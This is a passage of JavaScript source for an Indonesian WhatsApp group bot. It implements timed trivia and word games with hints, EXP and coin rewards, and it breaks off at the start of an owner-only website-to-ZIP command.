          const tipeRandom = Math.random() > 0.5

          const soalText = tipeRandom
            ? `Apa nama unsur dengan lambang *${data.lambang}*?`
            : `Apa lambang unsur *${data.unsur}*?`
          const jawabanText = tipeRandom ? data.unsur : data.lambang

          await reply(sock, jid, `╭─[ ⚗️ *ᴛᴇʙᴀᴋ ᴋɪᴍɪᴀ* ]\n│ ⬡ ${soalText}\n│ ⬡ ⏰ ᴡᴀᴋᴛᴜ: \`40 detik\`\n│ ⬡ 💰 ʀᴇᴡᴀʀᴅ: \`+${reward.exp} EXP +${reward.gold} Koin\`\n╰─⬣\n\n> ✦ _ᴋᴇᴛɪᴋ ᴊᴀᴡᴀʙᴀɴɴʏᴀ!_`, msg)

          const wrongCount = {}
          const clueTimer = setTimeout(async () => {
            const g = getActiveGame(jid)
            if (!g) return
            await sock.sendMessage(jid, { text: `> 💡 *ʜɪɴᴛ:* ${tipeRandom ? `ʟᴀᴍʙᴀɴɢ: \`${data.lambang}\`` : `ɴᴀᴍᴀ: \`${data.unsur.slice(0, 3)}...\``}` })
          }, 20000)

          const timer = setTimeout(async () => {
            clearGame(jid)
            await sock.sendMessage(jid, { text: `> ⏰ *ᴡᴀᴋᴛᴜ ʜᴀʙɪꜱ!*\n> ⬡ ᴊᴀᴡᴀʙᴀɴɴʏᴀ: *${jawabanText}*` })
          }, 40000)

          gameState.set(jid, { type: 'tebakkimia', jawaban: jawabanText, starter: sender, timer, clueTimer, wrongCount, reward })
        } catch (e) {
          await reply(sock, jid, `> ❌ ɢᴀɢᴀʟ: ${e.message}`, msg)
        }
        break
      }

      //---------------------[ SIAPAKAHAKU ] -----------------------\\

      case 'siapakahaku': {
        if (!isGroup(jid)) return reply(sock, jid, msgText.onlyGroup, msg)
        if (hasActiveGame(jid)) return reply(sock, jid, `> ⬣ *ᴍᴀꜱɪʜ ᴀᴅᴀ ꜱᴇꜱɪ ɢᴀᴍᴇ ᴅɪ ꜱɪɴɪ*, ꜱᴇʟᴇꜱᴀɪᴋᴀɴ ᴅᴜʟᴜ ꜱᴇʙᴇʟᴜᴍ ᴍᴜʟᴀɪ ʏᴀɴɢ ʙᴀʀᴜ ʏᴀ!`, msg)
        await reactLoading()
        try {
          const data = await fetchGame('siapakahaku')
          const reward = rollReward('siapakahaku')

          await reply(sock, jid, `╭─[ 🤔 *ꜱɪᴀᴘᴀᴋᴀʜ ᴀᴋᴜ?* ]\n│ ⬡ ${data.soal}\n│ ⬡ ⏰ ᴡᴀᴋᴛᴜ: \`40 detik\`\n│ ⬡ 💰 ʀᴇᴡᴀʀᴅ: \`+${reward.exp} EXP +${reward.gold} Koin\`\n╰─⬣\n\n> ✦ _ꜱɪᴀᴘᴀᴋᴀʜ ᴀᴋᴜ?_`, msg)

          const wrongCount = {}
          const clueTimer = setTimeout(async () => {
            const g = getActiveGame(jid)
            if (!g) return
            await sock.sendMessage(jid, { text: `> 💡 *ʜɪɴᴛ:* ʜᴜʀᴜꜰ ᴀᴡᴀʟ → \`${data.jawaban[0]}...\`` })
          }, 20000)

          const timer = setTimeout(async () => {
            clearGame(jid)
            await sock.sendMessage(jid, { text: `> ⏰ *ᴡᴀᴋᴛᴜ ʜᴀʙɪꜱ!*\n> ⬡ ᴊᴀᴡᴀʙᴀɴɴʏᴀ: *${data.jawaban}*` })
          }, 40000)

          gameState.set(jid, { type: 'siapakahaku', jawaban: data.jawaban, starter: sender, timer, clueTimer, wrongCount, reward })
        } catch (e) {
          await reply(sock, jid, `> ❌ ɢᴀɢᴀʟ: ${e.message}`, msg)
        }
        break
      }

      //---------------------[ ASAHOTAK ] -----------------------\\

      case 'asahotak': {
        if (!isGroup(jid)) return reply(sock, jid, msgText.onlyGroup, msg)
        if (hasActiveGame(jid)) return reply(sock, jid, `> ⬣ *ᴍᴀꜱɪʜ ᴀᴅᴀ ꜱᴇꜱɪ ɢᴀᴍᴇ ᴅɪ ꜱɪɴɪ*, ꜱᴇʟᴇꜱᴀɪᴋᴀɴ ᴅᴜʟᴜ ꜱᴇʙᴇʟᴜᴍ ᴍᴜʟᴀɪ ʏᴀɴɢ ʙᴀʀᴜ ʏᴀ!`, msg)
        await reactLoading()
        try {
          const data = await fetchGame('asahotak')
          const reward = rollReward('asahotak')

          await reply(sock, jid, `╭─[ 🧠 *ᴀꜱᴀʜ ᴏᴛᴀᴋ* ]\n│ ⬡ ${data.soal}\n│ ⬡ ⏰ ᴡᴀᴋᴛᴜ: \`40 detik\`\n│ ⬡ 💰 ʀᴇᴡᴀʀᴅ: \`+${reward.exp} EXP +${reward.gold} Koin\`\n╰─⬣\n\n> ✦ _ᴊᴀᴡᴀʙ ᴅᴇɴɢᴀɴ ʙᴇɴᴀʀ!_`, msg)

          const wrongCount = {}
          const clueTimer = setTimeout(async () => {
            const g = getActiveGame(jid)
            if (!g) return
            await sock.sendMessage(jid, { text: `> 💡 *ʜɪɴᴛ:* ᴀᴡᴀʟᴀɴ → \`${data.jawaban.slice(0, 3)}...\`` })
          }, 20000)

          const timer = setTimeout(async () => {
            clearGame(jid)
            await sock.sendMessage(jid, { text: `> ⏰ *ᴡᴀᴋᴛᴜ ʜᴀʙɪꜱ!*\n> ⬡ ᴊᴀᴡᴀʙᴀɴɴʏᴀ: *${data.jawaban}*` })
          }, 40000)

          gameState.set(jid, { type: 'asahotak', jawaban: data.jawaban, starter: sender, timer, clueTimer, wrongCount, reward })
        } catch (e) {
          await reply(sock, jid, `> ❌ ɢᴀɢᴀʟ: ${e.message}`, msg)
        }
        break
      }

      //---------------------[ TEKATEKI ] -----------------------\\

      case 'tekateki': {
        if (!isGroup(jid)) return reply(sock, jid, msgText.onlyGroup, msg)
        if (hasActiveGame(jid)) return reply(sock, jid, `> ⬣ *ᴍᴀꜱɪʜ ᴀᴅᴀ ꜱᴇꜱɪ ɢᴀᴍᴇ ᴅɪ ꜱɪɴɪ*, ꜱᴇʟᴇꜱᴀɪᴋᴀɴ ᴅᴜʟᴜ ꜱᴇʙᴇʟᴜᴍ ᴍᴜʟᴀɪ ʏᴀɴɢ ʙᴀʀᴜ ʏᴀ!`, msg)
        await reactLoading()
        try {
          const data = await fetchGame('tekateki')
          const reward = rollReward('tekateki')

          await reply(sock, jid, `╭─[ 💡 *ᴛᴇᴋᴀ-ᴛᴇᴋɪ* ]\n│ ⬡ ${data.soal}\n│ ⬡ ⏰ ᴡᴀᴋᴛᴜ: \`40 detik\`\n│ ⬡ 💰 ʀᴇᴡᴀʀᴅ: \`+${reward.exp} EXP +${reward.gold} Koin\`\n╰─⬣\n\n> ✦ _ᴛᴇʙᴀᴋ ᴛᴇᴋᴀ-ᴛᴇᴋɪɴʏᴀ!_`, msg)

          const wrongCount = {}
          const clueTimer = setTimeout(async () => {
            const g = getActiveGame(jid)
            if (!g) return
            await sock.sendMessage(jid, { text: `> 💡 *ᴄʟᴜᴇ:* ʜᴜʀᴜꜰ ᴀᴡᴀʟ → \`${data.jawaban[0]}...\`` })
          }, 20000)

          const timer = setTimeout(async () => {
            clearGame(jid)
            await sock.sendMessage(jid, { text: `> ⏰ *ᴡᴀᴋᴛᴜ ʜᴀʙɪꜱ!*\n> ⬡ ᴊᴀᴡᴀʙᴀɴɴʏᴀ: *${data.jawaban}*` })
          }, 40000)

          gameState.set(jid, { type: 'tekateki', jawaban: data.jawaban, starter: sender, timer, clueTimer, wrongCount, reward })
        } catch (e) {
          await reply(sock, jid, `> ❌ ɢᴀɢᴀʟ: ${e.message}`, msg)
        }
        break
      }

      //---------------------[ TEBAKTEBAKAN ] -----------------------\\

      case 'tebaktebakan': {
        if (!isGroup(jid)) return reply(sock, jid, msgText.onlyGroup, msg)
        if (hasActiveGame(jid)) return reply(sock, jid, `> ⬣ *ᴍᴀꜱɪʜ ᴀᴅᴀ ꜱᴇꜱɪ ɢᴀᴍᴇ ᴅɪ ꜱɪɴɪ*, ꜱᴇʟᴇꜱᴀɪᴋᴀɴ ᴅᴜʟᴜ ꜱᴇʙᴇʟᴜᴍ ᴍᴜʟᴀɪ ʏᴀɴɢ ʙᴀʀᴜ ʏᴀ!`, msg)
        await reactLoading()
        try {
          const data = await fetchGame('tebaktebakan')
          const reward = rollReward('tebaktebakan')

          await reply(sock, jid, `╭─[ 🎲 *ᴛᴇʙᴀᴋ-ᴛᴇʙᴀᴋᴀɴ* ]\n│ ⬡ ${data.soal}\n│ ⬡ ⏰ ᴡᴀᴋᴛᴜ: \`40 detik\`\n│ ⬡ 💰 ʀᴇᴡᴀʀᴅ: \`+${reward.exp} EXP +${reward.gold} Koin\`\n╰─⬣\n\n> ✦ _ᴛᴇʙᴀᴋ!_`, msg)

          const wrongCount = {}
          const clueTimer = setTimeout(async () => {
            const g = getActiveGame(jid)
            if (!g) return
            await sock.sendMessage(jid, { text: `> 💡 *ᴄʟᴜᴇ:* ᴀᴡᴀʟᴀɴ → \`${data.jawaban[0]}...\`` })
          }, 20000)

          const timer = setTimeout(async () => {
            clearGame(jid)
            await sock.sendMessage(jid, { text: `> ⏰ *ᴡᴀᴋᴛᴜ ʜᴀʙɪꜱ!*\n> ⬡ ᴊᴀᴡᴀʙᴀɴɴʏᴀ: *${data.jawaban}*` })
          }, 40000)

          gameState.set(jid, { type: 'tebaktebakan', jawaban: data.jawaban, starter: sender, timer, clueTimer, wrongCount, reward })
        } catch (e) {
          await reply(sock, jid, `> ❌ ɢᴀɢᴀʟ: ${e.message}`, msg)
        }
        break
      }

      //---------------------[ LENGKAPIKALIMAT ] -----------------------\\

      case 'lengkapikalimat': {
        if (!isGroup(jid)) return reply(sock, jid, msgText.onlyGroup, msg)
        if (hasActiveGame(jid)) return reply(sock, jid, `> ⬣ *ᴍᴀꜱɪʜ ᴀᴅᴀ ꜱᴇꜱɪ ɢᴀᴍᴇ ᴅɪ ꜱɪɴɪ*, ꜱᴇʟᴇꜱᴀɪᴋᴀɴ ᴅᴜʟᴜ ꜱᴇʙᴇʟᴜᴍ ᴍᴜʟᴀɪ ʏᴀɴɢ ʙᴀʀᴜ ʏᴀ!`, msg)
        await reactLoading()
        try {
          const data = await fetchGame('lengkapikalimat')
          const reward = rollReward('lengkapikalimat')

          await reply(sock, jid, `╭─[ ✍️ *ʟᴇɴɢᴋᴀᴘɪ ᴋᴀʟɪᴍᴀᴛ* ]\n│ ⬡ ${data.pertanyaan}\n│ ⬡ ⏰ ᴡᴀᴋᴛᴜ: \`40 detik\`\n│ ⬡ 💰 ʀᴇᴡᴀʀᴅ: \`+${reward.exp} EXP +${reward.gold} Koin\`\n╰─⬣\n\n> ✦ _ʟᴇɴɢᴋᴀᴘɪ ᴋᴀʟɪᴍᴀᴛɴʏᴀ!_`, msg)

          const wrongCount = {}
          const clueTimer = setTimeout(async () => {
            const g = getActiveGame(jid)
            if (!g) return
            await sock.sendMessage(jid, { text: `> 💡 *ᴄʟᴜᴇ:* ʜᴜʀᴜꜰ ᴀᴡᴀʟ → \`${data.jawaban[0]}...\`` })
          }, 20000)

          const timer = setTimeout(async () => {
            clearGame(jid)
            await sock.sendMessage(jid, { text: `> ⏰ *ᴡᴀᴋᴛᴜ ʜᴀʙɪꜱ!*\n> ⬡ ᴊᴀᴡᴀʙᴀɴɴʏᴀ: *${data.jawaban}*` })
          }, 40000)

          gameState.set(jid, { type: 'lengkapikalimat', jawaban: data.jawaban, starter: sender, timer, clueTimer, wrongCount, reward })
        } catch (e) {
          await reply(sock, jid, `> ❌ ɢᴀɢᴀʟ: ${e.message}`, msg)
        }
        break
      }

      //---------------------[ CAKLONTONG ] -----------------------\\

      case 'caklontong': {
        if (!isGroup(jid)) return reply(sock, jid, msgText.onlyGroup, msg)
        if (hasActiveGame(jid)) return reply(sock, jid, `> ⬣ *ᴍᴀꜱɪʜ ᴀᴅᴀ ꜱᴇꜱɪ ɢᴀᴍᴇ ᴅɪ ꜱɪɴɪ*, ꜱᴇʟᴇꜱᴀɪᴋᴀɴ ᴅᴜʟᴜ ꜱᴇʙᴇʟᴜᴍ ᴍᴜʟᴀɪ ʏᴀɴɢ ʙᴀʀᴜ ʏᴀ!`, msg)
        await reactLoading()
        try {
          const data = await fetchGame('caklontong')
          const reward = rollReward('caklontong')

          await reply(sock, jid, `╭─[ 😂 *ᴄᴀᴋ ʟᴏɴᴛᴏɴɢ* ]\n│ ⬡ ${data.soal}\n│ ⬡ ⏰ ᴡᴀᴋᴛᴜ: \`40 detik\`\n│ ⬡ 💰 ʀᴇᴡᴀʀᴅ: \`+${reward.exp} EXP +${reward.gold} Koin\`\n╰─⬣\n\n> ✦ _ᴛᴇʙᴀᴋ ʟᴜᴄᴜ-ʟᴜᴄᴜᴀɴ!_`, msg)

          const wrongCount = {}
          const clueTimer = setTimeout(async () => {
            const g = getActiveGame(jid)
            if (!g) return
            await sock.sendMessage(jid, { text: `> 💡 *ᴄʟᴜᴇ:* ${data.deskripsi}` })
          }, 20000)

          const timer = setTimeout(async () => {
            clearGame(jid)
            await sock.sendMessage(jid, { text: `> ⏰ *ᴡᴀᴋᴛᴜ ʜᴀʙɪꜱ!*\n> ⬡ ᴊᴀᴡᴀʙᴀɴɴʏᴀ: *${data.jawaban}*\n> _${data.deskripsi}_` })
          }, 40000)

          gameState.set(jid, { type: 'caklontong', jawaban: data.jawaban, deskripsi: data.deskripsi, starter: sender, timer, clueTimer, wrongCount, reward })
        } catch (e) {
          await reply(sock, jid, `> ❌ ɢᴀɢᴀʟ: ${e.message}`, msg)
        }
        break
      }

      //---------------------[ SUSUNKATA ] -----------------------\\

      case 'susunkata': {
        if (!isGroup(jid)) return reply(sock, jid, msgText.onlyGroup, msg)
        if (hasActiveGame(jid)) return reply(sock, jid, `> ⬣ *ᴍᴀꜱɪʜ ᴀᴅᴀ ꜱᴇꜱɪ ɢᴀᴍᴇ ᴅɪ ꜱɪɴɪ*, ꜱᴇʟᴇꜱᴀɪᴋᴀɴ ᴅᴜʟᴜ ꜱᴇʙᴇʟᴜᴍ ᴍᴜʟᴀɪ ʏᴀɴɢ ʙᴀʀᴜ ʏᴀ!`, msg)
        await reactLoading()
        try {
          const data = await fetchGame('susunkata')
          const reward = rollReward('susunkata')

          await reply(sock, jid, `╭─[ 🔀 *ꜱᴜꜱᴜɴ ᴋᴀᴛᴀ* ]\n│ ⬡ *ᴋᴀᴛᴇɢᴏʀɪ:* ${data.tipe}\n│ ⬡ *ᴀᴄᴀᴋᴀɴ:* \`${data.soal}\`\n│ ⬡ ⏰ ᴡᴀᴋᴛᴜ: \`40 detik\`\n│ ⬡ 💰 ʀᴇᴡᴀʀᴅ: \`+${reward.exp} EXP +${reward.gold} Koin\`\n╰─⬣\n\n> ✦ _ꜱᴜꜱᴜɴ ʜᴜʀᴜꜰ-ʜᴜʀᴜꜰɴʏᴀ ᴊᴀᴅɪ ᴋᴀᴛᴀ ʏᴀɴɢ ʙᴇɴᴀʀ!_`, msg)

          const wrongCount = {}
          const clueTimer = setTimeout(async () => {
            const g = getActiveGame(jid)
            if (!g) return
            await sock.sendMessage(jid, { text: `> 💡 *ʜɪɴᴛ:* ʜᴜʀᴜꜰ ᴀᴡᴀʟ → \`${data.jawaban[0]}\`, ᴘᴀɴᴊᴀɴɢ \`${data.jawaban.length}\` ʜᴜʀᴜꜰ` })
          }, 20000)

          const timer = setTimeout(async () => {
            clearGame(jid)
            await sock.sendMessage(jid, { text: `> ⏰ *ᴡᴀᴋᴛᴜ ʜᴀʙɪꜱ!*\n> ⬡ ᴊᴀᴡᴀʙᴀɴɴʏᴀ: *${data.jawaban}*` })
          }, 40000)

          gameState.set(jid, { type: 'susunkata', jawaban: data.jawaban, starter: sender, timer, clueTimer, wrongCount, reward })
        } catch (e) {
          await reply(sock, jid, `> ❌ ɢᴀɢᴀʟ: ${e.message}`, msg)
        }
        break
      }

      //---------------------[ SURAH ] -----------------------\\

      case 'surah': {
        if (!isGroup(jid)) return reply(sock, jid, msgText.onlyGroup, msg)
        if (hasActiveGame(jid)) return reply(sock, jid, `> ⬣ *ᴍᴀꜱɪʜ ᴀᴅᴀ ꜱᴇꜱɪ ɢᴀᴍᴇ ᴅɪ ꜱɪɴɪ*, ꜱᴇʟᴇꜱᴀɪᴋᴀɴ ᴅᴜʟᴜ ꜱᴇʙᴇʟᴜᴍ ᴍᴜʟᴀɪ ʏᴀɴɢ ʙᴀʀᴜ ʏᴀ!`, msg)
        await reactLoading()
        try {
          const data = await fetchGame('surah')
          const reward = rollReward('surah')

          await sock.sendMessage(jid, {
            audio: { url: data.audio },
            mimetype: 'audio/mpeg',
            ptt: false,
          }, { quoted: fakeEventCombo })
          await reply(sock, jid, `╭─[ 🕌 *ᴛᴇʙᴀᴋ ꜱᴜʀᴀʜ* ]\n│ ⬡ ᴀʏᴀᴛ ᴅᴀʀɪ ꜱᴜʀᴀʜ ᴀᴘᴀ ɪɴɪ?\n│ ⬡ *ᴛᴇᴋꜱ:* ${data.text.slice(0, 60)}...\n│ ⬡ ⏰ ᴡᴀᴋᴛᴜ: \`40 detik\`\n│ ⬡ 💰 ʀᴇᴡᴀʀᴅ: \`+${reward.exp} EXP +${reward.gold} Koin\`\n╰─⬣\n\n> ✦ _ꜱᴇʙᴜᴛ ɴᴀᴍᴀ ꜱᴜʀᴀʜɴʏᴀ!_`, msg)

          const jawabanArr = [data.surah.name, data.surah.englishName]
          const wrongCount = {}
          const clueTimer = setTimeout(async () => {
            const g = getActiveGame(jid)
            if (!g) return
            await sock.sendMessage(jid, { text: `> 💡 *ʜɪɴᴛ:* ᴊᴜᴢ ᴋᴇ-\`${data.juz}\`, ꜱᴜʀᴀʜ ᴋᴇ-\`${data.surah.number}\`` })
          }, 20000)

          const timer = setTimeout(async () => {
            clearGame(jid)
            await sock.sendMessage(jid, { text: `> ⏰ *ᴡᴀᴋᴛᴜ ʜᴀʙɪꜱ!*\n> ⬡ ꜱᴜʀᴀʜ: *${data.surah.name}* (${data.surah.englishName})` })
          }, 40000)

          gameState.set(jid, { type: 'surah', jawaban: data.surah.englishName, jawabanArr, surahName: data.surah.name, starter: sender, timer, clueTimer, wrongCount, reward })
        } catch (e) {
          await reply(sock, jid, `> ❌ ɢᴀɢᴀʟ: ${e.message}`, msg)
        }
        break
      }

      //---------------------[ KARAKTERFREEFIRE ] -----------------------\\

      case 'karakterfreefire': {
        if (!isGroup(jid)) return reply(sock, jid, msgText.onlyGroup, msg)
        if (hasActiveGame(jid)) return reply(sock, jid, `> ⬣ *ᴍᴀꜱɪʜ ᴀᴅᴀ ꜱᴇꜱɪ ɢᴀᴍᴇ ᴅɪ ꜱɪɴɪ*, ꜱᴇʟᴇꜱᴀɪᴋᴀɴ ᴅᴜʟᴜ ꜱᴇʙᴇʟᴜᴍ ᴍᴜʟᴀɪ ʏᴀɴɢ ʙᴀʀᴜ ʏᴀ!`, msg)
        await reactLoading()
        try {
          const data = await fetchGame('karakter-freefire')
          const reward = rollReward('karakter_freefire')

          await sock.sendMessage(jid, {
            image: { url: data.gambar },
            caption: `╭─[ 🔥 *ᴛᴇʙᴀᴋ ᴋᴀʀᴀᴋᴛᴇʀ ꜰꜰ* ]\n│ ⬡ ᴋᴀʀᴀᴋᴛᴇʀ ꜰʀᴇᴇ ꜰɪʀᴇ ꜱɪᴀᴘᴀ ɪɴɪ?\n│ ⬡ ⏰ ᴡᴀᴋᴛᴜ: \`40 detik\`\n│ ⬡ 💰 ʀᴇᴡᴀʀᴅ: \`+${reward.exp} EXP +${reward.gold} Koin\`\n╰─⬣\n\n> ✦ _ᴛᴇʙᴀᴋ ɴᴀᴍᴀɴʏᴀ!_`,
            contextInfo: { isForwarded: true, forwardingScore: 999, forwardedNewsletterMessageInfo: { newsletterJid: config.channelId, newsletterName: config.channelName, serverMessageId: 143 } }
          }, { quoted: fakeEventCombo })

          const wrongCount = {}
          const clueTimer = setTimeout(async () => {
            const g = getActiveGame(jid)
            if (!g) return
            await sock.sendMessage(jid, { text: `> 💡 *ʜɪɴᴛ:* ᴀᴡᴀʟᴀɴ → \`${data.name[0]}...\`` })
          }, 20000)

          const timer = setTimeout(async () => {
            clearGame(jid)
            await sock.sendMessage(jid, { text: `> ⏰ *ᴡᴀᴋᴛᴜ ʜᴀʙɪꜱ!*\n> ⬡ ᴊᴀᴡᴀʙᴀɴɴʏᴀ: *${data.name}*` })
          }, 40000)

          gameState.set(jid, { type: 'karakterfreefire', jawaban: data.name, starter: sender, timer, clueTimer, wrongCount, reward })
        } catch (e) {
          await reply(sock, jid, `> ❌ ɢᴀɢᴀʟ: ${e.message}`, msg)
        }
        break
      }

      //---------------------[ MATHS ] -----------------------\\

      case 'maths': {
        if (!isGroup(jid)) return reply(sock, jid, msgText.onlyGroup, msg)
        if (hasActiveGame(jid)) return reply(sock, jid, `> ⬣ *ᴍᴀꜱɪʜ ᴀᴅᴀ ꜱᴇꜱɪ ɢᴀᴍᴇ ᴅɪ ꜱɪɴɪ*, ꜱᴇʟᴇꜱᴀɪᴋᴀɴ ᴅᴜʟᴜ ꜱᴇʙᴇʟᴜᴍ ᴍᴜʟᴀɪ ʏᴀɴɢ ʙᴀʀᴜ ʏᴀ!`, msg)
        await reactLoading()
        try {
          const level = text.trim() || 'easy'
          const validLevels = ['noob','easy','medium','hard','extreme','impossible','impossible2','impossible3','impossible4','impossible5']
          if (!validLevels.includes(level)) return reply(sock, jid, `> ⬣ ʟᴇᴠᴇʟ ᴛɪᴅᴀᴋ ᴠᴀʟɪᴅ!\n> ⬡ ᴘɪʟɪʜᴀɴ: \`${validLevels.join(', ')}\``, msg)

          const data = await fetchGame('maths', { level })
          const reward = rollReward('maths')
          const waktuDetik = Math.floor((data.time || 20000) / 1000)

          await reply(sock, jid, `╭─[ ➕ *ᴍᴀᴛʜꜱ*\n│ ⬡ *ꜱᴏᴀʟ:* \`${data.str}\`\n│ ⬡ ⏰ ᴡᴀᴋᴛᴜ: \`${waktuDetik} detik\`\n│ ⬡ 🎁 ʙᴏɴᴜꜱ ᴇxᴘ: \`+${data.bonus || reward.exp}\`\n│ ⬡ 💰 ʀᴇᴡᴀʀᴅ: \`+${reward.gold} Koin\`\n╰─⬣\n\n> ✦ _ʜɪᴛᴜɴɢ ᴅᴀɴ ᴊᴀᴡᴀʙ!_`, msg)

          const wrongCount = {}
          const timer = setTimeout(async () => {
            clearGame(jid)
            await sock.sendMessage(jid, { text: `> ⏰ *ᴡᴀᴋᴛᴜ ʜᴀʙɪꜱ!*\n> ⬡ ᴊᴀᴡᴀʙᴀɴɴʏᴀ: *${data.result}*` })
          }, data.time || 20000)

          gameState.set(jid, { type: 'maths', jawaban: String(data.result), bonusExp: data.bonus || reward.exp, starter: sender, timer, wrongCount, reward })
        } catch (e) {
          await reply(sock, jid, `> ❌ ɢᴀɢᴀʟ: ${e.message}`, msg)
        }
        break
      }

      //---------------------[ CCSD ] -----------------------\\

      case 'ccsd': {
        if (!isGroup(jid)) return reply(sock, jid, msgText.onlyGroup, msg)
        if (hasActiveGame(jid)) return reply(sock, jid, `> ⬣ *ᴍᴀꜱɪʜ ᴀᴅᴀ ꜱᴇꜱɪ ɢᴀᴍᴇ ᴅɪ ꜱɪɴɪ*, ꜱᴇʟᴇꜱᴀɪᴋᴀɴ ᴅᴜʟᴜ ꜱᴇʙᴇʟᴜᴍ ᴍᴜʟᴀɪ ʏᴀɴɢ ʙᴀʀᴜ ʏᴀ!`, msg)
        await reactLoading()
        try {
            const matapelajaran = typeof text === 'string' && text.trim() !== '' ? text.trim() : 'bindo'
            const validMapel = ['bindo','tik','pkn','bing','penjas','pai','matematika','jawa','ips','ipa']
            if (!validMapel.includes(matapelajaran)) return reply(sock, jid, `> ⬣ ᴍᴀᴛᴀ ᴘᴇʟᴀᴊᴀʀᴀɴ ᴛɪᴅᴀᴋ ᴠᴀʟɪᴅ!\n> ⬡ ᴘɪʟɪʜᴀɴ: \`${validMapel.join(', ')}\``, msg)

            const data = await fetchGame('cc-sd', { matapelajaran, jumlahsoal: 1 })
            const soal = data.soal[0]
            const reward = rollReward('cc-sd')

            const opts = {}
            if (soal.semua_jawaban && Array.isArray(soal.semua_jawaban)) {
                for (const optObj of soal.semua_jawaban) {
                    const entries = Object.entries(optObj)
                    if (entries.length > 0) {
                        const [k, v] = entries[0]
                        opts[String(k).toLowerCase().trim()] = String(v)
                    }
                }
            }

            const jawabanBenarMentah = typeof soal.jawaban_benar === 'string' ? soal.jawaban_benar : ''
            const jawabanKey = jawabanBenarMentah.toLowerCase().trim().charAt(0)

            // Build soal canvas & send as image with fakequoted newsletter
            const soalCanvas = await buildCCSDCanvas(soal.pertanyaan, opts, null, null)
            const optsText = Object.entries(opts).map(([k, v]) => `│ ⬡ *${k.toUpperCase()}.* ${v}`).join('\n')
            const soalCaption = `╭─[ 📚 *ᴋᴜɪꜱ ꜱᴅ*\n│ ⬡ ❓ ${soal.pertanyaan}\n│\n${optsText}\n│\n│ ⬡ ⏳ ᴊᴀᴡᴀʙ ᴅᴀʟᴀᴍ *15 ᴅᴇᴛɪᴋ* (ᴋᴇᴛɪᴋ ᴀ / ʙ / ᴄ / ᴅ)\n│ ⬡ 💰 ʀᴇᴡᴀʀᴅ: \`~${reward.exp} EXP ~${reward.gold} Koin\`\n╰─⬣`

            await sock.sendMessage(jid, {
                image: soalCanvas,
                caption: soalCaption,
                contextInfo: {
                    isForwarded: true,
                    forwardingScore: 9999999,
                    forwardedNewsletterMessageInfo: {
                        newsletterJid: config.channelId,
                        newsletterName: config.channelName,
                        serverMessageId: 143
                    }
                }
            }, { quoted: msg })

            const timer = setTimeout(async () => {
                const g = getActiveGame(jid)
                if (!g) return
                clearGame(jid)
                await finishCCSDRound(sock, jid, g)
            }, 15000)

            gameState.set(jid, {
                type: 'ccsd',
                jawaban: jawabanKey,
                opts,
                pertanyaan: soal.pertanyaan,
                mapel: matapelajaran,
                starter: sender,
                timer,
                isPoll: false,
                reward,
                correctVoters: [],
                wrongVoters: []
            })
        } catch (e) {
            await reply(sock, jid, `> ❌ ɢᴀɢᴀʟ ᴍᴇᴍᴘʀᴏꜱᴇꜱ ɢᴀᴍᴇ: ${e.message}`, msg)
        }
        break
      }

      //---------------------[ FAMILY100 ] -----------------------\\

      case 'family100': {
        if (!isGroup(jid)) return reply(sock, jid, msgText.onlyGroup, msg)
        if (hasActiveGame(jid)) return reply(sock, jid, `> ⬣ *ᴍᴀꜱɪʜ ᴀᴅᴀ ꜱᴇꜱɪ ɢᴀᴍᴇ ᴅɪ ꜱɪɴɪ*, ꜱᴇʟᴇꜱᴀɪᴋᴀɴ ᴅᴜʟᴜ ꜱᴇʙᴇʟᴜᴍ ᴍᴜʟᴀɪ ʏᴀɴɢ ʙᴀʀᴜ ʏᴀ!`, msg)

        // Blokir AI selama game family100
        await reactLoading()
        try {
          const data = await fetchGame('family100')
          const reward = rollReward('family100')
          const totalJawaban = data.jawaban.length

          const canvas = await buildFamily100Canvas(data.soal, [], totalJawaban)
          await sock.sendMessage(jid, {
            image: canvas,
            caption: `╭─[ 👨‍👩‍👧 *ꜰᴀᴍɪʟʏ 100* ]\n│ ⬡ *ꜱᴏᴀʟ:* ${data.soal}\n│ ⬡ ᴀᴅᴀ *${totalJawaban} ᴊᴀᴡᴀʙᴀɴ* ʏᴀɴɢ ʜᴀʀᴜꜱ ᴅɪᴛᴇᴍᴜᴋᴀɴ!\n│ ⬡ 💰 ᴋɪꜱᴀʀᴀɴ ᴛɪᴀᴘ ᴊᴀᴡᴀʙᴀɴ: \`~${reward.exp} EXP ~${reward.gold} Koin\` (ᴀᴄᴀᴋ ᴘᴇʀ ᴊᴀᴡᴀʙᴀɴ)\n│ ⬡ ꜱᴇᴍᴜᴀ ᴏʀᴀɴɢ ʙɪꜱᴀ ᴊᴀᴡᴀʙ!\n╰─⬣\n\n> ✦ _ᴋᴇᴛɪᴋ ᴊᴀᴡᴀʙᴀɴ ᴋᴀʟɪᴀɴ ꜱᴀᴛᴜ ᴘᴇʀ ꜱᴀᴛᴜ!_\n> ✦ _ᴋᴇᴛɪᴋ \`${prefix}outgame\` ᴜɴᴛᴜᴋ ʙᴇʀʜᴇɴᴛɪ (ʜᴀɴʏᴀ ʏᴀɴɢ ᴍᴜʟᴀɪ)_`,
            contextInfo: { isForwarded: true, forwardingScore: 999, forwardedNewsletterMessageInfo: { newsletterJid: config.channelId, newsletterName: config.channelName, serverMessageId: 143 } }
          }, { quoted: fakeEventCombo })

          const timer = setTimeout(async () => {
            const g = getActiveGame(jid)
            if (!g) return
            const answered = g.family.answered
            const remaining = data.jawaban.filter(j => !answered.includes(j))
            clearGame(jid)
            await sock.sendMessage(jid, {
              text: `> ⏰ *ꜰᴀᴍɪʟʏ 100 ꜱᴇʟᴇꜱᴀɪ!*\n> ⬡ ᴛᴇʀᴊᴀᴡᴀʙ: *${answered.length}/${totalJawaban}*\n> ⬡ ꜱɪꜱᴀ ᴊᴀᴡᴀʙᴀɴ: ${remaining.map(j => `_${j}_`).join(', ')}`
            })
          }, 300000) // 5 menit -- dinaikkan dari 3 menit, reward sekarang acak & banyak jawaban perlu waktu lebih

          gameState.set(jid, {
            type: 'family100',
            soal: data.soal,
            jawaban: data.jawaban,
            starter: sender,
            timer,
            family: {
              answered: [],
              answerers: {}
            },
            blockAI: true
          })
        } catch (e) {
          await reply(sock, jid, `> ❌ ɢᴀɢᴀʟ: ${e.message}`, msg)
        }
        break
      }

      // ── WEBTOZIP: mirror website manual ke ZIP ──

      //---------------------[ WEBTOZIP ] -----------------------\\

      case 'webtozip': {
        if (!isOwnerMsg) return reply(sock, jid, msgText.ownerOnly, msg)
        const _wtzInput = String(text || '').trim()
        if (!_wtzInput) {
